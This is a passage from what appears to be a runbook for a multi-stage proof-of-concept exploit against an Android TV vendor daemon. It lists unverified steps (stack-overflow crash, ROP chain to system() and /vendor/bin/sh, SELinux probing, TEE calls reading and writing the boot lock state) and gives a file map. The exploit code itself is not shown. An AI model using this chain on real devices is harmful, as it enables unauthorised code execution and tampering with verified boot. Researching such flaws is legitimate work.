  mismatches). Unicorn emulation: read lock_state=1 writes `01 00 00 00`;
  write mode does INVOKE `func=3 attr=1 a0=0 session=0x1234` and writes
  `00 00 00 00`; both do 10 memcpy / 2 opens / 3 ioctls and fault at
  `0x41414140` with `stack_chk_fail=False`. `libssmpoc-tee.so` contains
  `mode=read_lock_state`, `SSM_TEE5_FIRE`, `SSM_TEE_RESULT_A`;
  `libssmpoc-teewrite.so` contains `write_lock_state`, `SSM_TEE6_NOTE`,
  `SSM_TEE_RESULT_A`. `ssmpoc-tee-sdk34.apk` (`com.ssmpoc.tee`) and
  `ssmpoc-teewrite-sdk34.apk` (`com.ssmpoc.teewrite`) have activity
  `com.f01.poc.MainActivity`, zero permissions, embedded `libf01poc.so` equal
  to their build `.so`, `classes.dex` = F01 dex (1712 B).

---

## 7. What was NOT verified (open proof gaps)

1. **No device execution.** The APKs were never installed or launched; every
   runtime behavior (service lookup, vtable scan outcome, exact leak words,
   restore outcome, stage-2 crash/restart/restore) is unverified at runtime.
2. **Stage-2 crash semantics.** `__stack_chk_fail` abort and the poisoned-LR
   crash are expected from static code, not observed. The exact timing of
   init's restart and of the client's reconnect/restore loop is untested.
3. **Stage-3 ROP chain.** The chain is designed and statically verified
   (gadget bytes, PLT relocation, bionic `/vendor/bin/sh` resolution and the
   `system_control` SELinux `vendor_shell_exec` execute_no_trans allow per note
   01b765), but never executed. Unverified live: `system()` spawning
   `/vendor/bin/sh`, the file creation, the crash at 0x2d568, init's restart
   timing within the ~30 s reconnect window, the `readSysfs` marker readback,
   and the 136-byte restore. A `64-byte`-only command string was not tried; no
   interactive shell/persistence is built (single `system(cmd)` shot only).
4. **Runtime state of `ssm_data`.** File presence/size and the initial 16
   bytes were not observed live. The restore-step verify would flag anything
   unexpected.
5. **`getBootEnv` sanity callback (stage 0)** was validated only by its
   declaration matching the shipped V1.1 mangled signature; the callback ABI
   was not executed.
6. **Live unit is 15016191, not 15640252.** Static parity is byte-identical
   for `systemcontrol`, `libpqcontrol.so`, and SELinux/ueventd policy; a
   15640252 unit was not touched.
7. **Fallback path.** If the runtime vtable scan did not find the exported
   method addresses (e.g. due to a different proxy layout), the client falls
   back to the offsets derived from the offline APS2 decode — not exercised.
8. **Visual UI + teardown fix on a device.** The new Activity (background
   thread, `runOnUiThread`, full-screen layout, green `FIX APPLIED
   SUCCESSFULLY / ROP_PROOF_OK` / red `FAILED` text) was built and verified
   offline only; it has not been launched, and the teardown fix has not been
   exercised at runtime after the rebuild.
9. **Stage-4 probe on a device.** Two live stage-4 runs confirmed the ROP chain
   (daemon crashed at 0x0444d56c and restarted) and the fresh
   `ssm_rop_proof_s4` marker, and exposed two SELinux constraints: `append` is
   denied on `param_tv_file` (`>>` aborted sh) and `printf` resolves to toybox
   (`execute_no_trans` denied), so `tee_probe` stayed empty. Additional live
   AVCs: `misc_block_device` read denied; mksh `read` issued ioctl 0x5401
   (BLKGETSIZE64) on `env_device`, denied. The current 954-char command
   (N=1036) uses only `echo`/shell builtins + `/vendor/bin/awk`, open-only
   block tests and the fresh marker, and has been host-mksh validated but not
   yet re-run live: live rc values, `tee_probe` text and `probe=ok` remain
   unverified; expected SELinux outcomes come from policy analysis.
10. **Stage-5 TEE AVB TA on a device.** Built and statically verified only
    (C++/Python/layout parity + Unicorn emulation); never executed live. Live
    `/dev/tee0` open / TEE_IOC_VERSION / OPEN_SESSION / READ_LOCK_STATE,
    `tee_result` content and the state parse are unverified.
11. **Stage-6 WRITE_LOCK_STATE on a device.** Built and statically verified
    only (C++/Python write-mode parity + Unicorn emulation); never executed
    live. Live TA_AVB_CMD_WRITE_LOCK_STATE acceptance, the `tee_result` value
    (write `a` is VALUE_INPUT 0, so `00000000` is expected regardless of the TA
    outcome; the TA `ret` field is not captured) and confirmation of lock state
    via the stage-5 READ remain unverified. Only for the locked/green unit with
    explicit approval.

---

## 8. File map

```
poc_ssm/
  RUNBOOK.md                         this file
  FIX_VERIFICATION.md                native teardown fix + visual UI verification
  build.sh                           native build (8 .so + 8 PIE executables)
  build_apk.sh                       APK packaging + signing (9 packages)
  apk/AndroidManifest-template.xml   manifest template (package/label substituted)
  apk/debug.keystore                 local debug signing key (password android)
  apk/visual/java/com/f01/poc/MainActivity.java  new on-screen confirmation UI
  src/ssm_client.cpp                 the client (stage 0/1/2/3/4/5/6, all logic)
  src/stage5_payload.h               C++ stage-5/6 READ/WRITE_LOCK_STATE payload builder
  reference/                         analyst stage-5 builder/emulator + layout dump
  src/jni_bridge.cpp                 JNI wrapper Java_com_f01_poc_MainActivity_runPoc
  src/dl_android_stub.c, .map        libdl_android.so stub for libvndksupport
  libs/                              staged/patched libraries + classes.dex
  tools/decode_aps2_vtable.py        ABI/vtable resolver (offline)
  tools/extract_ndk.py               NDK zip bin extraction helper
  tools/verify.sh                    offline verification -> evidence/
  tools/stage5_builder_test.cpp      host harness for src/stage5_payload.h
  tools/verify_stage5_payload.py     stage-5/6 payload parity verifier (C++/ref/layout, read+write)
  evidence/build_verification.txt    captured verification output
  build/                             built libraries, executables, APKs, SHA256SUMS
  build/apk_visual/                  visual javac classes + D8 classes.dex
  build/apk/<variant>/               intermediate aapt2/zip/sign dirs
```